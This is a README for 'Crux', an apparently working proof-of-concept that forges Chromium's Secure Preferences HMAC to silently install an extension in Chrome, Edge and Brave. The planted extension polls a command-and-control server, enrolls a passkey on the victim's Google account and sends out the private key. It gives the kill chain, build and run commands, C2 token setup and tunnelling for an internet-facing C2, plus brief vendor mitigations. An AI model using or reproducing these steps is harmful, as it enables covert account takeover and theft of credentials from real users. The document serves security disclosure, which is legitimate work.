# Crux

Silent Chromium extension installation via Secure Preferences HMAC forgery,
leading to passkey enrollment and private-key exfiltration — no admin rights,
no browser exploit, no memory corruption.

**Status: unpatched.** Reported to Google, Microsoft, and Brave; classified
infeasible twice.

Demo video: https://youtu.be/e7GNxgTDEQw
X post: https://x.com/Damzam275/status/2130216302187024517

## The bug

Every Chromium-based browser keeps a `Secure Preferences` file per profile
(`%LOCALAPPDATA%\<Browser>\User Data\<Profile>\Secure Preferences`).
Extension entries inside it are protected by an HMAC whose seed is stored
in `Local State` — a file any process running as the same user can read.

Because the MAC key material is derivable locally, an unprivileged process
can:

1. Parse the profile's `Secure Preferences` JSON.
2. Recompute valid HMACs for modified content.
3. Inject a fully-formed extension entry (manifest, granted permissions,
   active permissions, path, version) that the browser accepts as
   user-installed on next start.

Result: **arbitrary silent extension install** on Chrome, Edge, and Brave —
all profiles, no UAC, no consent screen, no exploit primitives.

## The kill chain

```
Crux.exe (unsigned, no admin)
  └─> forge Secure Preferences HMAC ──> extension planted
        └─> background.js polls C2 every 45s
              └─> batchexecute RPC chain (pure fetch, no page)
                    └─> passkey enrollment on victim's google.com
                          └─> private key scalar + credential ID -> C2
```

- `src/` — C++ installer. Patches `Secure Preferences`, restores on
  `--delete`, probes privileges, enumerates all profiles of all three
  browsers.
- `bin/ext/` — the planted extension. C2 polling, token-gated, RPC-driven
  passkey enrollment via Google's internal batchexecute endpoints.
- `bin/c2_server.py` — C2 receiver. Token auth (`X-C2-Token`), writes
  exfiltrated keys to `bin/KEY/`.
- `auto_auth/` — auxiliary auto-auth extension variant.

## Reproduction

```bat
build.bat            :: builds bin\Crux.exe
bin\Crux.exe         :: install (all browsers, all profiles)
bin\Crux.exe --delete:: uninstall

python bin\c2_server.py   :: start C2 on :8080
```

`Crux.exe` resolves `ext\`, `pack_crx3.py`, and `start.url` relative to its
own directory — keep the `bin\` layout intact.

### C2 token (required)

Generate once and paste the same value into both files:

```bat
python -c "import secrets; print(secrets.token_hex(32))"
```

- `bin/c2_server.py` → `TOKEN = "..."`
- `bin/ext/background.js` → `C2_TOKEN = '...'`

### Internet-facing C2 (optional)

`bin/c2_server.py` listens on `0.0.0.0`. For a quick tunnel:

```bat
bin\tunnel.bat
```

(bundled `cloudflared` is not included — download from
https://github.com/cloudflare/cloudflared/releases, or set `c2_url` in
`chrome.storage.local` at runtime.)

## Scope / notes

- Tested on Chrome, Edge, Brave — current builds, Windows.
- Requires only same-user execution. No elevation, no kernel, no exploit.
- The extension payload requests only Google host permissions; WebAuthn
  passkey enrollment is bound to `rpId=google.com` by design.
- Exfiltrated key material is inert once the corresponding passkey is
  deleted from the Google account.

## Mitigations (for vendors)

- Bind Secure Preferences HMAC to a key outside user-readable storage
  (or to the browser process only).
- Treat `Local State` + profile files as a single trust domain and stop
  deriving integrity keys from user-readable material.
- Surface externally-planted extension entries (e.g., flag extensions
  whose registration predates any UI consent event).

## Disclaimer

Security research PoC. For authorized testing only. The author is not
responsible for misuse.
